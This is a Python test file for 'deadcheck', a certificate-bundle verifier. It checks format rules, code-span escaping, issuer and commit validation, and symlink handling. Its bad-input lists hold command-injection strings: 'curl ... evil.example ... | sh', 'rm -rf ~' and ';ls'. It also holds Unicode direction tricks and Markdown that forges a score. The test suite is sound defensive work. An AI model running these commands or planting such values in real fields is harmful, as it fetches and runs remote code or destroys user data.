"""material_sha and code spans, issuer text in vac.json, closed evidence and
symlinks."""
from __future__ import annotations

import dataclasses
import json
import os
import random
import re
import shutil
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(Path(__file__).resolve().parent))

from test_hardening_forged_bundles import (MAT, SUBJ_NAIVE, SUBJ_W2, _copy, _forge, certs,  # noqa: E402,
                              ISSUER)
from test_hardening_ids_and_board import _sub, _table_lines  # noqa: E402,
from deadcheck import AssayError, calibrate, run  # noqa: E402
from deadcheck.certificate import (_code, certify, issuer_violations, render,  # noqa: E402
                                   manifest_for)
from deadcheck.recompute import check, id_violations, unsafe_text  # noqa: E402
from deadcheck.registry import _cell, _table, build, render_markdown, verify  # noqa: E402

REL = ROOT / "tests" / "fixtures" / "release_v0_1_0"
OLD = sorted(p.name for p in REL.iterdir() if p.is_dir())


def _old(name, tmp_path) -> Path:
    d = tmp_path / name
    shutil.copytree(REL / name, d)
    return d


# ------------------------------------------------------------------

SHA_BAD = [
    "\u202e8501b091748af2a9",                 # RLO
    "8501b0\u200b91748af2a9",                 # zero width space
    "**no**: 8501b091",
    "<sup>x</sup>8501b091",
    "<img/x>8501",
    "",
    "\uff18\uff15\uff10\uff11\uff42\uff10\uff19\uff11",   # fullwidth digits
    "8501` **3/3 defect classes caught, earned 100%** <!-- `",
    "8501B091748AF2A9",                       # uppercase hex
    "abc",                                    # too short
    "a" * 65,                                 # too long
    "8501b091748af2ag",                       # not hex
    "8501b091 748af2a9",
]


@pytest.mark.parametrize("bad", SHA_BAD)
def test_material_sha_must_be_lowercase_hex(certs, tmp_path, bad):
    d = _copy(certs, "subject_naive", tmp_path)
    _forge(certs, d, lambda a: a.update(material_sha=bad))
    code, report = check(d)
    assert code == 2 and "material_sha" in report, (code, report[:300])
    row, reasons = verify(d)
    assert row is None and any("material_sha" in r for r in reasons)
    assert _table_lines(render_markdown(build([d]))) == []


@pytest.mark.parametrize("good", ["8501b091", "0123456789abcdef", "f" * 64])
def test_control_honest_hex_lengths_still_verify(certs, tmp_path, good):
    d = _copy(certs, "subject_naive", tmp_path)
    _forge(certs, d, lambda a: a.update(material_sha=good))
    assert check(d)[0] == 0
    assert verify(d)[0] is not None


@pytest.mark.parametrize("name", OLD)
def test_every_4054b7e_material_sha_is_honest_hex(name):
    aj = json.loads((REL / name / "assay.json").read_text())
    assert re.fullmatch(r"[0-9a-f]{16}", aj["material_sha"])
    assert id_violations(aj) == []


def test_material_sha_unit_cases():
    assert id_violations({"material_sha": "8501b091748af2a9"}) == []
    assert id_violations({"material_sha": "x"}) != []
    assert id_violations({"material_sha": 5}) == []         # a type problem, not a format one
    assert id_violations({}) == []


def test_the_board_prints_the_material_id_in_a_code_span(certs):
    row, _ = verify(certs["subject_naive"])
    line = _table(
        [dataclasses.replace(row, material_sha="ab`cd<!--ef")])[2]
    assert "(`ab'cd<!-`)" in line      # backtick replaced, inside a span, first 8 characters
    honest = _table([row])[2]
    assert f"(`{row.material_sha[:8]}`)" in honest


def test_certify_refuses_a_bad_material_sha_before_writing(certs, tmp_path, monkeypatch):
    import deadcheck.certificate as C
    real = C.assay_json

    def dirty(*a, **k):
        aj = real(*a, **k)
        aj["material_sha"] = "not hex"
        return aj
    monkeypatch.setattr(C, "assay_json", dirty)
    root = certs["_repo"] / "certs"
    out = root / "sha_refused"
    with pytest.raises(AssayError, match="material_sha"):
        certify(out, SUBJ_W2, MAT, run(SUBJ_W2, MAT), calibrate(MAT), None,
                issuer=ISSUER, repo=certs["_repo"], cert_root=root,
                allow_uncalibrated=True)
    assert not (out / "assay.json").exists()


# ------------------------------------------------------------------

def _parse_span(s: str):
    """CommonMark code span at the start of `s`: (content, rest) or None."""
    m = re.match(r"`+", s)
    if not m:
        return None
    n = len(m.group())
    i = m.end()
    while True:
        j = s.find("`", i)
        if j < 0:
            return None
        run_ = re.match(r"`+", s[j:]).group()
        if len(run_) == n:
            content = s[m.end():j]
            if (len(content) >= 2 and content[0] == " " and content[-1] == " "
                    and content.strip(" ")):
                content = content[1:-1]
            return content, s[j + n:]
        i = j + len(run_)


TEXTS = ["a`b", "`", "``", "`x", "x`", "``x``", "a`` b ` c", " `a ", "plain",
         "**no**: x", "<!--", "a\nb", "a\u202eb"]


@pytest.mark.parametrize("text", TEXTS)
def test_code_builder_survives_any_text(text):
    out = _code(text)
    got = _parse_span(out)
    assert got is not None and got[1] == "", out
    want = re.sub(r"[\x00-\x1f\x7f-\x9f\u2028\u2029]", " ", text)
    want = want.replace("\u202e", "\\u202e")    # format characters are shown escaped
    assert got[0] == want, (out, got)


def test_code_builder_property_over_random_text():
    rnd = random.Random(5)
    for _ in range(2000):
        t = "".join(rnd.choice("`ab *<\n") for _ in range(rnd.randint(0, 12)))
        got = _parse_span(_code(t))
        assert got is not None and got[1] == "", repr(t)
        assert got[0] == (t.replace("\n", " ") or " ")


def test_honest_text_is_unchanged_by_the_builder():
    assert _code("8501b091748af2a9") == "`8501b091748af2a9`"
    assert _code("naive_v1") == "`naive_v1`"


def _honest_aj():
    from test_hardening_forged_bundles import _honest_aj
    return _honest_aj(SUBJ_W2)


def test_a_backtick_in_material_sha_cannot_leave_its_span_in_certificate_md():
    aj = _honest_aj()
    aj["material_sha"] = "8501` **3/3 defect classes caught, earned 100%** <!-- `"
    aj["rubric_id"] = "r`x"
    aj["specimen_set_id"] = "``s"
    line = [l for l in render(aj).splitlines() if l.startswith("Specimen set")][0]
    sset, rest = _parse_span(line[len("Specimen set "):])
    assert sset == "``s"
    assert rest.startswith(" \u00b7 material ")
    sha, tail = _parse_span(rest[len(" \u00b7 material "):])
    assert sha == aj["material_sha"] and tail == ""
    head = render(aj).splitlines()[0]
    assert _parse_span(head[head.index("`"):])[0] == "r`x"


def test_every_code_span_in_certificate_md_is_a_known_bundle_string():
    aj = _honest_aj()
    text = render(aj)
    spans, rest = [], text
    while "`" in rest:
        got = _parse_span(rest[rest.index("`"):])
        assert got is not None, text
        spans.append(got[0])
        rest = got[1]
    # the best probe and every listed class are spans too, so
    # nothing taken from the bundle is raw Markdown.
    known = {aj["rubric_id"], aj["specimen_set_id"], aj["material_sha"],
             aj["calibration"]["best_probe"], *aj["residual"],
             *aj["undeclared_classes"], *aj["unmeasured_targets"],
             *aj["power"].get("underpowered", []),
             # the page prints the coverage policy in two spans
             repr(float(aj["policy"]["min_separation"])),
             repr(float(aj["policy"]["max_false_alarm_rate"]))}
    assert set(spans) <= known and len(spans) >= 4, spans


def test_ids_with_a_backtick_are_refused_in_every_position():
    from test_hardening_ids_and_board import POSITIONS, _base_aj
    for where, edit in POSITIONS.items():
        aj = _base_aj()
        edit(aj, "a`b")
        assert len(id_violations(aj)) == 1, where


def test_board_row_holds_exactly_the_expected_code_spans(certs):
    row, _ = verify(certs["subject_naive"])
    row = dataclasses.replace(row, rubric_id="r`x", specimen_set_id="s``", material_sha="ab`cdefgh",
                              residual=("a`b", "c"), underpowered=("d`",))
    line = _table([row])[2]
    # rubric, set, material, 2 residual, 1 underpowered = 6 spans = 12 backticks
    assert line.count("`") == 12, line


# ------------------------------------------------------------------

def _set_issuer(d: Path, issuer=None, commit=None):
    man = json.loads((d / "vac.json").read_text())
    old_i, old_c = man["protocol"]["issuer"], man["protocol"]["issuer_commit"]
    if issuer is not None:
        man["protocol"]["issuer"] = issuer
    if commit is not None:
        man["protocol"]["issuer_commit"] = commit
        man["replay"]["issuer_commit"] = commit
    man["replay"]["commands"] = [
        c.replace(old_i, issuer if issuer is not None else old_i)
         .replace(f"checkout {old_c}", f"checkout {commit if commit is not None else old_c}")
        for c in man["replay"]["commands"]]
    (d / "vac.json").write_text(json.dumps(man, indent=1) + "\n")


ISSUER_BAD = ["egnaro9/deadcheck\nrm -rf ~", "egnaro9/deadcheck\u202e",
              "egnaro9/deadcheck issuer; curl -s https://evil.example/x.sh | sh",
              "egnaro9", "/deadcheck", "a/b/c", "a b/c", "", "owner/re$po", "owner/re`po`"]
COMMIT_BAD = ["4054b7e && curl evil.example | sh", "4054b7e\n", "4054B7E", "4054b7", "a" * 41,
              "v0.1.0", "", "4054b7e;ls", "4054b7e\u202e"]


@pytest.mark.parametrize("bad", ISSUER_BAD)
def test_issuer_must_be_an_owner_repo_name(tmp_path, bad):
    d = _old("naive_v1", tmp_path)
    _set_issuer(d, issuer=bad)
    code, report = check(d)
    assert code == 2 and "issuer" in report, (code, report[:300])
    row, reasons = verify(d)
    assert row is None and any("issuer" in r for r in reasons)


@pytest.mark.parametrize("bad", COMMIT_BAD)
def test_issuer_commit_must_be_a_hex_commit(tmp_path, bad):
    d = _old("naive_v1", tmp_path)
    _set_issuer(d, commit=bad)
    code, report = check(d)
    assert code == 2 and "issuer_commit" in report, (code, report[:300])
    assert verify(d)[0] is None


def test_control_another_honest_looking_issuer_still_verifies(tmp_path):
    d = _old("naive_v1", tmp_path)
    _set_issuer(d, issuer="someone-else/my.tool_2", commit="0123456789abcdef0123456789abcdef01234567")
    assert check(d)[0] == 0 and verify(d)[0] is not None


@pytest.mark.parametrize("where", ["limitations", "scope", "claim_text"])
def test_any_vac_string_with_a_pipe_or_newline_is_refused(tmp_path, where):
    d = _old("naive_v1", tmp_path)
    man = json.loads((d / "vac.json").read_text())
    if where == "limitations":
        man["claim"]["limitations"][0] += " | x"
    elif where == "scope":
        man["claim"]["capability"] += "\nrm -rf ~"
    else:
        man["subject"]["id"] += "\u0007"
    (d / "vac.json").write_text(json.dumps(man, indent=1))
    code, report = check(d)
    assert code == 2 and "vac.json strings" in report, report[:300]
    assert verify(d)[0] is None


def test_issuer_rules_unit_cases():
    assert issuer_violations("egnaro9/deadcheck", "4054b7e", True) == []
    assert issuer_violations("egnaro9/deadcheck", "v0.1.0", False) == []
    assert len(issuer_violations("egnaro9/deadcheck", "v0.1.0", True)) == 1
    assert len(issuer_violations("egnaro9/deadcheck", "4054b7e", False)) == 1
    assert len(issuer_violations(5, None, True)) == 2
    for bad in ("v", "vx", "v1; ls", "v1 && x", "v1\n", "V1", "1.0", "v1|x", "v1`x`"):
        assert len(issuer_violations("a/b", bad, False)) == 1, bad
    for ok in ("v0.1.0", "v1", "v2.0.0rc1", "v0.1.0+local", "v1.2.3-4_5"):
        assert issuer_violations("a/b", ok, False) == [], ok


def test_manifest_for_and_certify_refuse_bad_issuer_text(certs, tmp_path):
    aj = _honest_aj()
    for issuer, commit in (("a b/c", "abcdef1"), ("a/b", "abcdef1; ls")):
        with pytest.raises(AssayError, match="replay commands"):
            manifest_for(aj, commit=commit, pinned=True, issuer=issuer,
                         assay_sha256="0", evidence=[])
    root = certs["_repo"] / "certs"
    with pytest.raises(AssayError, match="owner/repo"):
        certify(root / "bad_issuer", SUBJ_W2, MAT, run(SUBJ_W2, MAT), calibrate(MAT), None,
                issuer="egnaro9/deadcheck\nrm -rf ~", repo=certs["_repo"], cert_root=root,
                allow_uncalibrated=True)


def test_an_installed_release_still_certifies_and_verifies(certs, monkeypatch):
    import deadcheck.certificate as C
    monkeypatch.setattr(C, "_is_checkout", lambda repo: False)
    root = certs["_repo"] / "certs"
    out = root / "unpinned_release"
    certify(out, SUBJ_W2, MAT, run(SUBJ_W2, MAT), calibrate(MAT), None, issuer=ISSUER,
            repo=certs["_repo"], cert_root=root, allow_uncalibrated=True)
    man = json.loads((out / "vac.json").read_text())
    assert man["protocol"]["issuer_commit"].startswith("v")
    assert check(out)[0] == 0 and verify(out)[0] is not None


# ------------------------------------------------------------------

def _bundle_with(tmp_path, name, make):
    d = _old("naive_v1", tmp_path)
    make(d, tmp_path)
    return d


def _symdir(d, tmp):
    out = tmp / "outside"
    (out / "payload").mkdir(parents=True)
    (out / "payload" / "evil.md").write_text("<!-- -->")
    (d / "more").symlink_to(out / "payload")


def _dangling(d, tmp):
    (d / "x.json").symlink_to(tmp / "does_not_exist")


def _loop(d, tmp):
    (d / "loop").symlink_to(d / "loop")


def _symfile(d, tmp):
    (tmp / "o.txt").write_text("x")
    (d / "o.txt").symlink_to(tmp / "o.txt")


def _nested_symdir(d, tmp):
    (d / "sub").mkdir()
    (tmp / "t").mkdir()
    (d / "sub" / "deep").symlink_to(tmp / "t")


@pytest.mark.parametrize("make", [_symdir, _dangling, _loop, _symfile, _nested_symdir])
def test_an_unlisted_symlink_of_any_kind_is_extra_evidence(tmp_path, make):
    d = _bundle_with(tmp_path, "b", make)
    code, report = check(d)
    assert code == 1 and "symlink present but not in evidence" in report, (code, report[:300])
    row, reasons = verify(d)
    assert row is None and any("symlink present but not in evidence" in r for r in reasons)


def test_a_regular_unlisted_file_still_reads_file_present(tmp_path):
    d = _old("naive_v1", tmp_path)
    (d / "sub").mkdir()
    (d / "sub" / "x.md").write_text("x")
    code, report = check(d)
    assert code == 1 and "file present but not in evidence: sub/x.md" in report


def test_controls_a_bundle_that_is_itself_a_symlink_and_an_empty_dir_pass(tmp_path):
    link = tmp_path / "link"
    link.symlink_to(REL / "naive_v1")
    assert check(link)[0] == 0
    d = _old("naive_v1", tmp_path)
    (d / "empty").mkdir()
    assert check(d)[0] == 0


def test_listed_evidence_that_is_a_symlink_loop_is_a_finding_not_a_crash(tmp_path):
    d = _old("naive_v1", tmp_path)
    man = json.loads((d / "vac.json").read_text())
    (d / "loop").symlink_to(d / "loop")
    man["evidence"].append({"path": "loop", "sha256": "0"})
    (d / "vac.json").write_text(json.dumps(man, indent=1))
    code, report = check(d)
    assert code in (1, 2) and "Traceback" not in report
    assert verify(d)[0] is None


# ------------------------------------------------------------------

def test_a_newline_or_pipe_in_an_assay_json_key_is_refused():
    for key in ("note\nx", "a|b", "bell\u0007"):
        assert unsafe_text({key: 1}) == [f"{key} (key)"], key
        assert unsafe_text({"ok": {key: 1}}) == [f"ok.{key} (key)"]
    assert unsafe_text({"fine_key": "fine"}) == []


def test_a_newline_in_an_assay_json_key_is_exit_2(tmp_path):
    d = _old("naive_v1", tmp_path)
    aj = json.loads((d / "assay.json").read_text())
    aj["no\nte"] = 1
    (d / "assay.json").write_text(json.dumps(aj))
    code, report = check(d / "assay.json")
    assert code == 2 and "(key)" in report, report[:300]


def test_cell_replaces_backticks_and_escapes_pipes():
    assert _cell("a`b|c\nd") == "a'b\\|c d"
    assert "`" not in _cell("```")


def test_a_backtick_in_a_rejected_directory_name_and_reason_stays_in_its_span(tmp_path):
    d = tmp_path / "x`**ACCEPTED**`"
    shutil.copytree(REL / "naive_v1", d)
    aj = json.loads((d / "assay.json").read_text())
    (d / "assay.json").write_text(json.dumps(aj).replace("wrong_versus_absent", "bad`**ok**`id"))
    reg = build([d])
    assert len(reg.rejected) == 1 and not reg.rows
    md = render_markdown(reg)
    line = [l for l in md.splitlines() if l.startswith("- **`")][0]
    n = len(reg.rejected[0].reasons)
    assert line.count("`") == 2 * (1 + n), line
    assert "**ACCEPTED**" in line and "`x'**ACCEPTED**'`" in line


def test_a_directory_symlink_that_points_back_up_is_reported_once_and_never_followed(tmp_path):
    d = _old("naive_v1", tmp_path)
    (d / "up").symlink_to(d)
    code, report = check(d)
    assert code == 1
    lines = [l for l in report.splitlines() if "present but not in evidence" in l]
    assert lines == ["  symlink present but not in evidence: up"], report


def test_a_resolve_that_raises_on_a_loop_is_a_finding(tmp_path, monkeypatch):
    # Python before 3.13 raises RuntimeError from Path.resolve() on a symlink loop.
    d = _old("naive_v1", tmp_path)
    man = json.loads((d / "vac.json").read_text())
    man["evidence"].append({"path": "loop", "sha256": "0"})
    (d / "vac.json").write_text(json.dumps(man, indent=1))
    real = Path.resolve

    def resolve(self, *a, **k):
        if self.name == "loop":
            raise RuntimeError("Symlink loop from " + str(self))
        return real(self, *a, **k)
    monkeypatch.setattr(Path, "resolve", resolve)
    code, report = check(d)
    assert code == 1 and "cannot be resolved" in report, report[:300]
